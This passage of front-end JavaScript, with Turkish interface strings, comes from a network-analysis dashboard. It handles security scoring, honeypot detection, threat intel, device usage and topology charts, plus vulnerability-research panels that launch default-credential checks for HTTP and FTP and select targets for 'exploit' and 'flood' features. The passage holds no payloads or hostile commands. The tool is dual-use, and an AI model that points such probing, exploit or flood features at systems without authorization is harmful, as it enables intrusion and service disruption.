      const entry=tasks?.active?.find(t=>t.id===currentSecurityTask);
      if(!entry || entry.status==='cancelled') {
        clearInterval(iv);
        if(entry?.status==='cancelled') handleSecurityCancelled({task_id:currentSecurityTask,target});
        else { currentSecurityTask=null; btn('sec-btn',false); stopBtn('sec-stop-btn',true); }
      }
    },1000);
  } else { btn('sec-btn',false); stopBtn('sec-stop-btn',true); }
};

window.stopSecurityCheck = async function() {
  if(!currentSecurityTask) { clog('security','Aktif güvenlik kontrolü yok','warn'); return; }
  const res=await cancelTask(currentSecurityTask);
  if(res?.status==='stopped') clog('security','⏹ Güvenlik kontrolü durduruluyor','warn');
};

function handleSecurityResult(data) {
  currentSecurityTask=null;
  btn('sec-btn',false);
  stopBtn('sec-stop-btn',true);
  setText('sec-threat-score', data.score||0);
  $('sec-threat-score').style.color=data.score>70?'var(--g)':data.score>40?'var(--w)':'var(--r)';
  clog('security',`${data.target}: Score ${data.score}/100 (${data.grade})`,'ok');
  const c=$('sec-console');
  if(c){
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=JSON.stringify(data,null,2);
    const empty=c.querySelector('.con-empty');if(empty)empty.remove();
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
}

function handleSecurityCancelled(data) {
  currentSecurityTask=null;
  btn('sec-btn',false);
  stopBtn('sec-stop-btn',true);
  clog('security',`⏹ Güvenlik kontrolü durduruldu${data?.target?' — '+data.target:''}`,'warn');
  const c=$('sec-console');
  if(c) {
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--w);font-size:11px;white-space:pre-wrap';
    pre.textContent=`⏹ Durduruldu${data?.target?' — '+data.target:''}`;
    const empty=c.querySelector('.con-empty'); if(empty) empty.remove();
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
}

window.runHoneypot = async function() {
  const field=$('hp-target');
  const target=(field?.value||'').trim()||($('sec-target')?.value||'').trim();
  if(!target){
    setText('hp-result','Hedef girin (veya Security hedef alanını doldurun).');
    clog('sec','Honeypot için hedef girin','warn');
    return;
  }
  if(field && !field.value) field.value=target;
  setText('hp-result','Gerçek sondalar çalışıyor...');
  const r=await api('/api/honeypot/detect?target='+encodeURIComponent(target));
  if(!r){setText('hp-result','API erişilemedi');return;}
  renderJson('hp-result',r);
  if(r.status==='error') clog('sec','Honeypot hatası: '+(r.reason||r.message||'unknown'),'err');
  else clog('sec',`Honeypot ${r.status}: is_honeypot=${r.is_honeypot} evidence=${r.evidence_count||0}`,'ok');
};

window.checkThreatIntel = async function() {
  const sel    = $('sec-sel')?.value;
  const input  = $('sec-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter an IP'); return; }
  if(currentThreatTask) { clog('threat_intel','Threat intel zaten çalışıyor','warn'); return; }

  btn('threat-btn',true);
  stopBtn('threat-stop-btn',false);
  const data=await api('/api/threat',{method:'POST',body:{target}});
  if(data?.task_id) {
    currentThreatTask=data.task_id;
    clog('threat_intel',`Threat intel: ${target}`,'info');
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
      const entry=tasks?.active?.find(t=>t.id===currentThreatTask);
      if(!entry || entry.status==='cancelled') {
        clearInterval(iv);
        if(entry?.status==='cancelled') handleThreatCancelled({task_id:currentThreatTask,target});
        else { currentThreatTask=null; btn('threat-btn',false); stopBtn('threat-stop-btn',true); }
      }
    },500);
  } else { btn('threat-btn',false); stopBtn('threat-stop-btn',true); }
};

window.stopThreatIntel = async function() {
  if(!currentThreatTask) { clog('threat_intel','Aktif threat intel yok','warn'); return; }
  const res=await cancelTask(currentThreatTask);
  if(res?.status==='stopped') clog('threat_intel','⏹ Threat intel durduruluyor','warn');
};

function handleThreatResult(data) {
  currentThreatTask=null;
  btn('threat-btn',false);
  stopBtn('threat-stop-btn',true);
  const score=Number(data.confidence||0);
  const scoreEl=$('sec-threat-score');
  if(scoreEl) {
    scoreEl.textContent=score;
    scoreEl.style.color=data.malicious?'var(--r)':(score>0?'var(--w)':'var(--g)');
  }
  const level=data.malicious?'err':(data.verdict==='ERROR'?'err':'info');
  clog('threat_intel',`${data.ip||data.target||''}: ${data.verdict||'checked'} · ${score}% · ${data.sources?.length||0} kaynak`,level);
  const c=$('sec-console');
  if(c) {
    const pre=document.createElement('pre');
    pre.style.cssText='color:var(--t);font-size:11px;white-space:pre-wrap';
    pre.textContent=JSON.stringify(data,null,2);
    const empty=c.querySelector('.con-empty'); if(empty) empty.remove();
    c.appendChild(pre); c.scrollTop=c.scrollHeight;
  }
}

function handleThreatCancelled(data) {
  currentThreatTask=null;
  btn('threat-btn',false);
  stopBtn('threat-stop-btn',true);
  clog('threat_intel',`⏹ Threat intel durduruldu${data?.target?' — '+data.target:''}`,'warn');
}

// ── LOGS ─────────────────────────────────────────────────────────────────────
window.loadLogs = async function() {
  const level=$('log-level')?.value||'all';
  const limit=parseInt($('log-limit')?.value||100);
  const data=await api('/api/logs');
  const el=$('log-entries');
  if(!el||!data) return;
  const logs=data.logs||[];
  const filtered=level==='all'?logs:logs.filter(l=>l.type===level);
  if(!filtered.length){el.textContent='No log entries.';return;}
  el.innerHTML=filtered.slice(0,limit).map(l=>
    `<div class="con-line ${l.type||'info'}"><span class="con-ts">${l.timestamp||''}</span>[${esc(l.type||'system')}] ${esc(l.message||'')}</div>`
  ).join('');
};

window.exportLogs = async function() {
  const data=await api('/api/logs');
  if(!data) return;
  const blob=new Blob([JSON.stringify(data,null,2)],{type:'application/json'});
  const a=document.createElement('a');
  a.href=URL.createObjectURL(blob);
  a.download=`netanalyzer-logs-${Date.now()}.json`;
  a.click();
  clog('system','Logs exported','ok');
};

// ── DEVICE DETAIL ─────────────────────────────────────────────────────────────
function deviceInfoHTML(ip, data) {
  const d = data?.device || {};
  const ports = Array.isArray(data?.open_ports) ? data.open_ports : [];
  const rows = [
    ['IP Adresi', ip],
    ['Kime ait', d.owner || d.hostname || d.vendor || 'Bilinmiyor'],
    ['Cihaz adı (Hostname)', d.hostname || '--'],
    ['MAC Adresi', d.mac || '--'],
    ['Üretici (Vendor)', d.vendor || '--'],
    ['Cihaz tipi', d.device_type || d.type || '--'],
    ['Durum', d.status || '--'],
    ['Ağ geçidi mi?', d.is_gateway ? 'Evet' : 'Hayır'],
    ['Bu makine mi?', d.is_self ? 'Evet' : 'Hayır'],
    ['Açık portlar', ports.length ? ports.join(', ') : 'Yok / taranmadı']
  ];
  return '<div style="font-family:var(--mono);font-size:11px;line-height:1.9">' +
    rows.map(([k,v]) => `<div><span style="color:var(--td)">${esc(k)}:</span> <span style="color:var(--c)">${esc(String(v))}</span></div>`).join('') +
    '</div>';
}

async function showDeviceInfo(ip) {
  if(!ip) return;
  const targets = ['topology-device-info','device-detail-content'].map(id=>$(id)).filter(Boolean);
  targets.forEach(el => { el.innerHTML = '<span class="dim">Sorgulanıyor...</span>'; });
  try {
    const data = await api(`/api/devices/${encodeURIComponent(ip)}/details`);
    const html = deviceInfoHTML(ip, data);
    targets.forEach(el => { el.innerHTML = html; });
    const dev = data?.device;
    if(dev) {
      const idx = devices.findIndex(d => d.ip === ip);
      if(idx >= 0) devices[idx] = Object.assign({}, devices[idx], dev);
      else devices.push(dev);
    }
    clog('topology', `${ip} → ${dev?.owner || dev?.vendor || 'bilinmiyor'}`, 'ok');
  } catch(e) {
    targets.forEach(el => { el.textContent = `Bilgi alınamadı: ${e.message}`; });
    clog('topology', `Device info error: ${e.message}`, 'err');
  }
}

window.loadDeviceDetails = async function(ip) {
  await showDeviceInfo(ip);
};

// ── DEVICE USAGE ──────────────────────────────────────────────────────────────
async function updateDeviceUsage() {
  const list=$('device-usage-list');
  let rows=[];
  try {
    const data = await api('/api/devices/usage');
    rows = data?.devices || [];
    setText('device-usage-total',
      `TOPLAM ${fmt(data?.total_in_mb*1048576||0)} IN / ${fmt(data?.total_out_mb*1048576||0)} OUT · ${data?.total_packets||0} paket`);
  } catch(e) {
    setText('device-usage-total','Kullanım verisi alınamadı');
  }

  if(!rows.length && devices.length) {
    rows = devices.map(d=>({
      ip:d.ip, hostname:d.hostname||'', packets:0,
      in_bytes:0, out_bytes:0, total_bytes:0,
      in_mb:0, out_mb:0, total_mb:0, in_pct:0, out_pct:0
    }));
  }

  deviceUsageHistory.push({
    t: Date.now(),
    rows: rows.slice(0,10).map(r=>({ ip:r.ip, packets:r.packets||0, total_mb:r.total_mb||0 }))
  });
  if(deviceUsageHistory.length>30) deviceUsageHistory.shift();

  updateDeviceBandwidthChart(rows);
  if(!list) return;
  if(!rows.length) {
    list.innerHTML='<div style="padding:32px;text-align:center;color:var(--td)">Henüz trafik verisi yok. Capture başlatın.</div>';
    return;
  }

  list.innerHTML=rows.map(r=>`
    <div style="display:flex;align-items:center;gap:12px;padding:10px;border-bottom:1px solid var(--b)">
      <div style="font-family:var(--mono);color:var(--c);width:130px">
        ${esc(r.ip)}
        <div style="font-size:9px;color:var(--td)">${esc(r.hostname||'')}</div>
      </div>
      <div style="flex:1">
        <div style="font-size:10px;color:var(--td);margin-bottom:3px">IN ${fmt(r.in_bytes||0)} · ${r.in_pct||0}%</div>
        <div style="background:var(--bg3);border-radius:3px;height:5px;overflow:hidden">
          <div style="width:${Math.min(100,Math.max(0,r.in_pct||0))}%;height:5px;background:var(--g);border-radius:3px"></div>
        </div>
      </div>
      <div style="flex:1">
        <div style="font-size:10px;color:var(--td);margin-bottom:3px">OUT ${fmt(r.out_bytes||0)} · ${r.out_pct||0}%</div>
        <div style="background:var(--bg3);border-radius:3px;height:5px;overflow:hidden">
          <div style="width:${Math.min(100,Math.max(0,r.out_pct||0))}%;height:5px;background:var(--c);border-radius:3px"></div>
        </div>
      </div>
      <div style="font-family:var(--mono);font-size:10px;color:var(--td);white-space:nowrap">${r.packets||0} pk</div>
    </div>
  `).join('');
}

function updateDeviceBandwidthChart(rows) {
  if(!charts.devBw) return;
  const top=(rows||[]).slice(0,8);
  charts.devBw.data.labels=top.map(r=>r.ip);
  charts.devBw.data.datasets[0].data=top.map(r=>r.in_mb||0);
  charts.devBw.data.datasets[1].data=top.map(r=>r.out_mb||0);
  charts.devBw.update('none');
}
window.updateDeviceUsage = updateDeviceUsage;

// ── CHARTS ───────────────────────────────────────────────────────────────────
function initCharts() {
  if(typeof Chart==='undefined') return;

  // Traffic chart
  const tCtx=$('traffic-chart')?.getContext('2d');
  if(tCtx) {
    charts.traffic=new Chart(tCtx,{
      type:'line',
      data:{labels:[],datasets:[{label:'Packets',data:[],borderColor:'#00d4ff',
        backgroundColor:'rgba(0,212,255,.08)',tension:.4,fill:true,pointRadius:0,borderWidth:1.5}]},
      options:{animation:false,responsive:true,maintainAspectRatio:false,
        plugins:{legend:{display:false}},
        scales:{x:{display:false},y:{display:true,grid:{color:'rgba(26,38,64,.5)'},
          ticks:{color:'#4a6580',font:{size:9}}}}}
    });
  }

  // Proto chart
  const pCtx=$('proto-chart')?.getContext('2d');
  if(pCtx) {
    charts.proto=new Chart(pCtx,{
      type:'doughnut',
      data:{labels:[],datasets:[{data:[],backgroundColor:['#00d4ff','#00ff9d','#ffb800','#ff4060','#c084fc','#f59e0b']}]},
      options:{responsive:true,maintainAspectRatio:false,animation:{duration:300},
        plugins:{legend:{labels:{color:'#7a9ab8',font:{family:'JetBrains Mono',size:10}}}}}
    });
  }

  // Ping chart
  const pgCtx=$('ping-chart')?.getContext('2d');
  if(pgCtx) {
    charts.ping=new Chart(pgCtx,{
      type:'bar',
      data:{labels:[],datasets:[{data:[],backgroundColor:'rgba(0,255,157,.5)',borderColor:'#00ff9d',borderWidth:1}]},
      options:{animation:false,responsive:true,maintainAspectRatio:false,
        plugins:{legend:{display:false}},
        scales:{x:{display:false},y:{grid:{color:'rgba(26,38,64,.5)'},ticks:{color:'#4a6580',font:{size:9}}}}}
    });
  }

  // Device bandwidth chart
  const dCtx=$('device-bandwidth-chart')?.getContext('2d');
  if(dCtx) {
    charts.devBw=new Chart(dCtx,{
      type:'bar',
      data:{labels:[],datasets:[
        {label:'IN MB',data:[],backgroundColor:'rgba(0,255,157,.5)',borderColor:'#00ff9d',borderWidth:1},
        {label:'OUT MB',data:[],backgroundColor:'rgba(0,212,255,.5)',borderColor:'#00d4ff',borderWidth:1}
      ]},
      options:{responsive:true,maintainAspectRatio:false,animation:{duration:300},
        plugins:{legend:{labels:{color:'#7a9ab8',font:{family:'JetBrains Mono',size:9}}}},
        scales:{y:{stacked:true,grid:{color:'rgba(26,38,64,.5)'},ticks:{color:'#4a6580',font:{size:9}}},
                x:{stacked:true,ticks:{color:'#7a9ab8',font:{family:'JetBrains Mono',size:9},maxRotation:30}}}}
    });
  }
}

function updateTrafficChart() {
  if(!charts.traffic) return;
  charts.traffic.data.labels=trafficData.labels;
  charts.traffic.data.datasets[0].data=trafficData.vals;
  charts.traffic.update('none');
}

function updateProtoChart() {
  if(!charts.proto) return;
  charts.proto.data.labels=Object.keys(protoStats);
  charts.proto.data.datasets[0].data=Object.values(protoStats);
  charts.proto.update('none');
}

function drawPingChart(times) {
  if(!charts.ping) return;
  charts.ping.data.labels=times.map((_,i)=>i+1);
  charts.ping.data.datasets[0].data=times;
  charts.ping.update();
}

// ── TOPOLOGY MAP (interactive, HiDPI) ────────────────────────────────────────
let topologyNodes = [];
const topoView = { k: 1, tx: 0, ty: 0, hover: null, drag: null, moved: false, inited: false };

function topoNodeSub(d) {
  if (!d) return '';
  return d.hostname || d.vendor || d.owner || (d.mac ? d.mac : '');
}

function topoTruncate(s, n) {
  s = String(s == null ? '' : s);
  return s.length > n ? s.slice(0, n - 1) + '…' : s;
}

function clampTopo() {
  const c = $('topology-canvas');
  if (!c) return;
  const W = c.clientWidth || 600, H = c.clientHeight || 360;
  const limX = W * 0.9, limY = H * 0.9;
  topoView.tx = Math.max(-limX, Math.min(limX, topoView.tx));
  topoView.ty = Math.max(-limY, Math.min(limY, topoView.ty));
}

function drawTopologyMap() {
  const canvas = $('topology-canvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const dpr = window.devicePixelRatio || 1;
  const W = canvas.clientWidth || 600, H = canvas.clientHeight || 360;
  if (canvas.width !== Math.round(W * dpr) || canvas.height !== Math.round(H * dpr)) {
    canvas.width = Math.round(W * dpr);
    canvas.height = Math.round(H * dpr);
  }
  ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
  ctx.clearRect(0, 0, W, H);

  const gw = network?.gateway, myIp = network?.ip;
  const cx = W / 2, cy = H / 2;
  topologyNodes = [];

  // Halka: bu cihaz + diğer cihazlar
  const ring = [];
  if (myIp) ring.push({ ip: myIp, kind: 'self' });
  (devices || []).forEach(function (d) {
    if (!d || !d.ip) return;
    if (d.ip === myIp || d.ip === gw) return;
    ring.push({ ip: d.ip, kind: 'device', device: d });
  });

  const rx = Math.max(70, Math.min(W * 0.34, 300));
  const ry = Math.max(55, Math.min(H * 0.34, 150));

  // Arka plan eş merkezli halkalar
  ctx.save();
  ctx.translate(topoView.tx, topoView.ty);
  ctx.scale(topoView.k, topoView.k);
  ctx.strokeStyle = 'rgba(0,212,255,.07)';
  ctx.lineWidth = 1;
  for (let i = 1; i <= 3; i++) {
    ctx.beginPath();
    ctx.ellipse(cx, cy, (rx * i) / 3 + 26, (ry * i) / 3 + 20, 0, 0, Math.PI * 2);
    ctx.stroke();
  }

  // Kenarlar
  ring.forEach(function (n, i) {
    const angle = -Math.PI / 2 + (i / Math.max(1, ring.length)) * Math.PI * 2;
    n.x = cx + Math.cos(angle) * rx;
    n.y = cy + Math.sin(angle) * ry;
    n.radius = n.kind === 'self' ? 11 : 9;

    ctx.beginPath();
    ctx.moveTo(cx, cy);
    ctx.lineTo(n.x, n.y);
    if (n.kind === 'self') {
      ctx.strokeStyle = 'rgba(0,255,157,.5)';
      ctx.setLineDash([5, 4]);
      ctx.lineWidth = 1.4;
    } else {
      ctx.strokeStyle = 'rgba(0,212,255,.16)';
      ctx.setLineDash([]);
      ctx.lineWidth = 1;
    }
    ctx.stroke();
    ctx.setLineDash([]);
  });

  // Gateway
  ctx.save();
  ctx.shadowBlur = 14;
  ctx.shadowColor = '#ffb800';
  ctx.fillStyle = '#ffb800';
  ctx.beginPath(); ctx.arc(cx, cy, 15, 0, Math.PI * 2); ctx.fill();
  ctx.restore();
  ctx.fillStyle = '#1a1206';
  ctx.font = 'bold 9px JetBrains Mono, Consolas, monospace';
  ctx.textAlign = 'center';
  ctx.fillText('GW', cx, cy + 3);
  ctx.fillStyle = '#ffb800';
  ctx.font = '9px JetBrains Mono, Consolas, monospace';
  ctx.fillText(topoTruncate(gw || '--', 22), cx, cy + 27);
  topologyNodes.push({ x: cx, y: cy, ip: gw, type: 'gateway', radius: 15 });

  // Halka düğümleri
  ring.forEach(function (n) {
    const d = n.device;
    let color = '#00d4ff';
    if (n.kind === 'self') color = '#00ff9d';
    else if (d && d.mac === null && d.hostname === null) color = '#ff4060';
    const hovered = topoView.hover && topoView.hover.ip === n.ip;

    if (hovered) {
      ctx.beginPath();
      ctx.arc(n.x, n.y, n.radius + 7, 0, Math.PI * 2);
      ctx.strokeStyle = color;
      ctx.lineWidth = 1.2;
      ctx.stroke();
    }
    ctx.save();
    ctx.shadowBlur = hovered ? 16 : 9;
    ctx.shadowColor = color;
    ctx.fillStyle = color;
    ctx.beginPath(); ctx.arc(n.x, n.y, n.radius, 0, Math.PI * 2); ctx.fill();
    ctx.restore();

    ctx.fillStyle = '#04121c';
    ctx.font = 'bold 8px JetBrains Mono, Consolas, monospace';
    ctx.textAlign = 'center';
    ctx.fillText(n.kind === 'self' ? 'ME' : 'PC', n.x, n.y + 3);

    ctx.fillStyle = '#c8d6e5';
    ctx.font = '8.5px JetBrains Mono, Consolas, monospace';
    ctx.fillText(topoTruncate(n.ip, 18), n.x, n.y + n.radius + 12);
    const sub = topoNodeSub(d);
    if (sub) {
      ctx.fillStyle = '#6b7b8d';
      ctx.font = '7.5px JetBrains Mono, Consolas, monospace';
      ctx.fillText(topoTruncate(sub, 20), n.x, n.y + n.radius + 22);
    }

    topologyNodes.push({ x: n.x, y: n.y, ip: n.ip, type: n.kind, radius: n.radius, device: d });
  });
  ctx.restore();

  // Düğüm yoksa bilgi
  if (!ring.length && !gw) {
    ctx.fillStyle = '#6b7b8d';
    ctx.font = '11px JetBrains Mono, Consolas, monospace';
    ctx.textAlign = 'center';
    ctx.fillText('Ağ bilgisi yok — Monitor veya Devices sekmesinden tarama başlat.', W / 2, H / 2 + 44);
  }

  const counter = $('topo-count');
  if (counter) counter.textContent = (topologyNodes.length) + ' düğüm · ' + (ring.length) + ' cihaz';
}

function topologyHit(clientX, clientY) {
  const canvas = $('topology-canvas');
  if (!canvas) return null;
  const rect = canvas.getBoundingClientRect();
  const mx = clientX - rect.left, my = clientY - rect.top;
  for (const n of topologyNodes) {
    const sx = n.x * topoView.k + topoView.tx;
    const sy = n.y * topoView.k + topoView.ty;
    const r = Math.max(11, (n.radius + 5) * topoView.k);
    const dx = mx - sx, dy = my - sy;
    if (dx * dx + dy * dy <= r * r) return n;
  }
  return null;
}

function topoZoom(factor, cx, cy) {
  const canvas = $('topology-canvas');
  if (!canvas) return;
  const W = canvas.clientWidth || 600, H = canvas.clientHeight || 360;
  cx = (cx == null) ? W / 2 : cx;
  cy = (cy == null) ? H / 2 : cy;
  const k2 = Math.max(0.6, Math.min(4, topoView.k * factor));
  const ratio = k2 / topoView.k;
  topoView.tx = cx - ratio * (cx - topoView.tx);
  topoView.ty = cy - ratio * (cy - topoView.ty);
  topoView.k = k2;
  clampTopo();
  drawTopologyMap();
}

function topoReset() {
  topoView.k = 1;
  topoView.tx = 0;
  topoView.ty = 0;
  drawTopologyMap();
}

function topoExport() {
  const canvas = $('topology-canvas');
  if (!canvas || !canvas.toBlob) return;
  canvas.toBlob(function (blob) {
    if (!blob) return;
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = 'network-topology-' + new Date().toISOString().slice(0, 19).replace(/[:T]/g, '-') + '.png';
    document.body.appendChild(a);
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); a.remove(); }, 1500);
  }, 'image/png');
}

window.topoZoom = topoZoom;
window.topoReset = topoReset;
window.topoExport = topoExport;

function initTopologyInteractions() {
  const canvas = $('topology-canvas');
  if (!canvas || topoView.inited) return;
  topoView.inited = true;
  const tip = $('topo-tip');

  function showTip(n, clientX, clientY) {
    if (!tip) return;
    if (!n) { tip.style.display = 'none'; return; }
    const host = canvas.parentElement.getBoundingClientRect();
    const bits = ['<b style="color:#00d4ff">' + (n.ip || '--') + '</b>'];
    if (n.type === 'gateway') bits.push('<div>Ağ geçidi (gateway)</div>');
    else if (n.type === 'self') bits.push('<div>Bu cihaz</div>');
    const sub = topoNodeSub(n.device);
    if (sub) bits.push('<div style="color:#8fb0c8">' + sub + '</div>');
    if (n.device && n.device.mac) bits.push('<div style="color:#6b7b8d">' + n.device.mac + '</div>');
    bits.push('<div style="color:#6b7b8d;margin-top:3px">tıkla → cihaz bilgisi</div>');
    tip.innerHTML = bits.join('');
    tip.style.display = 'block';
    const x = clientX - host.left + 14, y = clientY - host.top + 14;
    tip.style.left = Math.min(x, host.width - 200) + 'px';
    tip.style.top = Math.min(y, host.height - 80) + 'px';
  }

  canvas.addEventListener('mousemove', function (e) {
    if (topoView.drag) {
      const dx = e.clientX - topoView.drag.x;
      const dy = e.clientY - topoView.drag.y;
      if (Math.abs(dx) + Math.abs(dy) > 3) topoView.moved = true;
      topoView.tx = topoView.drag.tx + dx;
      topoView.ty = topoView.drag.ty + dy;
      clampTopo();
      drawTopologyMap();
      canvas.style.cursor = 'grabbing';
      if (tip) tip.style.display = 'none';
      return;
    }
    const hit = topologyHit(e.clientX, e.clientY);
    canvas.style.cursor = hit ? 'pointer' : 'grab';
    if ((hit && hit.ip) !== (topoView.hover && topoView.hover.ip)) {
      topoView.hover = hit;
      drawTopologyMap();
    }
    showTip(hit, e.clientX, e.clientY);
  });

  canvas.addEventListener('mousedown', function (e) {
    topoView.drag = { x: e.clientX, y: e.clientY, tx: topoView.tx, ty: topoView.ty };
    topoView.moved = false;
    canvas.style.cursor = 'grabbing';
  });

  window.addEventListener('mouseup', function (e) {
    if (!topoView.drag) return;
    const wasDrag = topoView.moved;
    topoView.drag = null;
    topoView.moved = false;
    canvas.style.cursor = 'grab';
    if (!wasDrag && canvas.contains(e.target)) {
      const hit = topologyHit(e.clientX, e.clientY);
      if (hit && hit.ip) {
        clog('topology', 'Selected: ' + hit.ip, 'info');
        setVal('nmap-target', hit.ip);
        showDeviceInfo(hit.ip);
      }
    }
  });

  canvas.addEventListener('mouseleave', function () {
    if (tip) tip.style.display = 'none';
    topoView.hover = null;
    drawTopologyMap();
  });

  canvas.addEventListener('dblclick', function () { topoReset(); });

  canvas.addEventListener('wheel', function (e) {
    e.preventDefault();
    const rect = canvas.getBoundingClientRect();
    topoZoom(e.deltaY < 0 ? 1.15 : 1 / 1.15, e.clientX - rect.left, e.clientY - rect.top);
  }, { passive: false });

  let resizeTimer = null;
  window.addEventListener('resize', function () {
    clearTimeout(resizeTimer);
    resizeTimer = setTimeout(function () { drawTopologyMap(); }, 150);
  });
}


// ── BANDWIDTH ────────────────────────────────────────────────────────────────
function handleBandwidthResult(data) {
  clog('bandwidth',`DL: ${data.download_mbps} Mbps | Lat: ${data.latency_avg_ms}ms | Jitter: ${data.jitter_ms}ms | Score: ${data.quality_score}`,'ok');
}

// ── INIT ─────────────────────────────────────────────────────────────────────
async function init() {
  initTabs();
  initTerminalInput();
  initEventBox();
  initNavScroll();
  connectWS();

  // Chart.js yerel kopyadan yüklenir (harici CDN yok).
  const script=document.createElement('script');
  script.src='/js/chart.umd.min.js?v=1';
  script.onload=()=>{ initCharts(); updateDeviceUsage(); };
  script.onerror=()=>{ clog('system','Chart.js yerel kopyası yüklenemedi','warn'); };
  document.head.appendChild(script);

  // Metrics her 5s
  setInterval(pollMetrics,5000);
  pollMetrics();

  // Device usage her 5s (gerçek trafik verisi)
  setInterval(updateDeviceUsage,5000);
  updateDeviceUsage();

  // Wireshark arayüz listesi (sistemde gerçekten var olanlar)
  loadInterfaces();

  // İlk network yükle — hemen selector'ları doldur
  setTimeout(async()=>{
    const res = await api('/api/network/current');
    const net = res?.network || res;
    if(net?.ip) {
      updateNetworkDisplay(net);  // fillSelectors() burada çağrılıyor
      clog('system', `Network: ${net.ip} | Gateway: ${net.gateway}`, 'ok');
    }
    // Cihazlar varsa ekle
    const devs = await api('/api/devices');
    if(Array.isArray(devs) && devs.length) {
      updateDeviceList(devs);  // fillSelectors() burada da çağrılıyor
    }
  }, 500);

  // Topology etkileşimleri (hover / tıkla / zoom / pan / PNG)
  initTopologyInteractions();

  // Nmap selector sync
  const nmapSel=$('nmap-target-sel');
  if(nmapSel) nmapSel.addEventListener('change',()=>setVal('nmap-target',nmapSel.value));

  // Vuln selector sync
  const vulnSel=$('vuln-sel');
  if(vulnSel) vulnSel.addEventListener('change',()=>setVal('vuln-target',vulnSel.value));

  // Ping selector sync
  const pingSel=$('ping-sel');
  if(pingSel) pingSel.addEventListener('change',()=>setVal('ping-target',pingSel.value));

  // Port selector sync
  const portSel=$('port-sel');
  if(portSel) portSel.addEventListener('change',()=>setVal('port-target',portSel.value));

  // Trace selector sync
  const traceSel=$('trace-sel');
  if(traceSel) traceSel.addEventListener('change',()=>setVal('trace-target',traceSel.value));

  // Security selector sync
  const secSel=$('sec-sel');
  if(secSel) secSel.addEventListener('change',()=>setVal('sec-target',secSel.value));

  // Aux selector sync
  const auxSel=$('aux-sel');
  if(auxSel) auxSel.addEventListener('change',()=>setVal('aux-target',auxSel.value));

  // Exploit selector sync
  const expSel=$('exp-sel');
  if(expSel) expSel.addEventListener('change',()=>setVal('exp-target',expSel.value));

  // Flood selector sync
  const floodSel=$('flood-sel');
  if(floodSel) floodSel.addEventListener('change',()=>setVal('flood-target',floodSel.value));

  // Device detail selector
  const devDetailSel=$('device-detail-sel');
  if(devDetailSel) devDetailSel.addEventListener('change',()=>window.loadDeviceDetails(devDetailSel.value));

  // Vuln profile change
  const vulnProfile=$('vuln-profile');
  if(vulnProfile) vulnProfile.addEventListener('change',()=>{
    const custom=$('vuln-custom-ports');
    if(custom) custom.style.display=vulnProfile.value==='custom'?'block':'none';
  });
}

// ── ADVANCED VULN RESEARCH (authz / cve / deep / tools) ───────────────────────
let currentDeepTask=null, currentToolTask=null;

function renderJson(id,obj){
  const el=$(id); if(el) el.textContent=JSON.stringify(obj,null,2);
}

window.loadAdvancedStatus=async function(){
  try{
    const [a,c,t]=await Promise.all([
      api('/api/authz/status'), api('/api/cve/status'), api('/api/tools/status')
    ]);
    renderJson('authz-status',{
      enforcement:a?.enforcement, loaded:a?.loaded, reason:a?.reason,
      engagement:a?.engagement, targets:a?.targets, audit_writable:a?.audit_writable
    });
    renderJson('cve-status',{
      available:c?.available, cve_count:c?.cve_count, feed_path:c?.feed_path,
      db_path:c?.db_path, storage:c?.storage, sqlite_available:c?.sqlite_available,
      sqlite_error:c?.sqlite_error, warning_code:c?.warning_code, warning:c?.warning,
      error:c?.error, note:c?.note
    });
    const toolSummary={};
    Object.entries(t||{}).forEach(([k,v])=>{ if(v&&typeof v==='object'&&'available' in v) toolSummary[k]=v.available?'KURULU':'YOK'; });
    renderJson('tools-status',{tools:toolSummary,note:t?.note});
  }catch(e){ console.error('advanced status',e); }
};

window.checkAuthz=async function(){
  const target=$('authz-target')?.value?.trim();
  renderJson('authz-status',await api('/api/authz/check',{method:'POST',body:{target,action:'vuln'}}));
};

window.matchCve=async function(){
  const product=$('cve-product')?.value?.trim();
  const version=$('cve-version')?.value?.trim();
  renderJson('cve-results',await api('/api/cve/match',{method:'POST',body:{product,version}}));
};

window.importCveFeed=async function(download){
  const consent=$('cve-consent')?.checked===true;
  const d=await api('/api/cve/import',{
    method:'POST',
    body:{consent,authorized:consent,download:download!==false}
  });
  renderJson('cve-results',d||{error:'no_response'});
  if(d?.status==='imported') await window.loadAdvancedStatus?.();
};

window.startDeepProbe=async function(){
  if(currentDeepTask){ clog('vuln','Derin doğrulama zaten çalışıyor','warn'); return; }
  const target=$('deep-target')?.value?.trim();
  const port=parseInt($('deep-port')?.value||'80',10);
  const checks=[];
  if($('deep-http')?.checked) checks.push('http_methods');
  if($('deep-tls')?.checked) checks.push('tls_enum');
  if($('deep-smb')?.checked) checks.push('smb_signing');
  if($('deep-creds')?.checked){ checks.push('http_basic_defaults'); checks.push('ftp_defaults'); }
  if(!target){ alert('Hedef girin'); return; }
  btn('deep-btn',true); stopBtn('deep-stop-btn',false);
  renderJson('deep-results',{status:'starting',target,port,checks});
  const data=await api('/api/vuln/deep',{method:'POST',body:{target,port,checks,ssl:[443,8443].includes(port)}});
  if(data?.task_id){
    currentDeepTask=data.task_id; activeTasks[data.task_id]={tool:'vuln_deep',target}; refreshTaskCount();
    pollDeep(data.task_id);
  } else { renderJson('deep-results',data); btn('deep-btn',false); stopBtn('deep-stop-btn',true); }
};

async function pollDeep(id){
  const iv=setInterval(async()=>{
    const d=await api('/api/vuln/deep/status/'+id);
    if(!d||d.status==='error'){ clearInterval(iv); renderJson('deep-results',d||{error:'not_found'}); resetDeep(); return; }
    if(d.status==='completed'||d.status==='cancelled'){
      clearInterval(iv); renderJson('deep-results',d); resetDeep();
    }
  },800);
}

function resetDeep(){ currentDeepTask=null; btn('deep-btn',false); stopBtn('deep-stop-btn',true); }

window.stopDeepProbe=async function(){
  if(!currentDeepTask) return;
  await api('/api/vuln/deep/cancel/'+currentDeepTask,{method:'POST'});
  clog('vuln','Derin doğrulama iptal edildi','warn');
};

function handleDeepProgress(d){
  if(!d||d.task_id!==currentDeepTask) return;
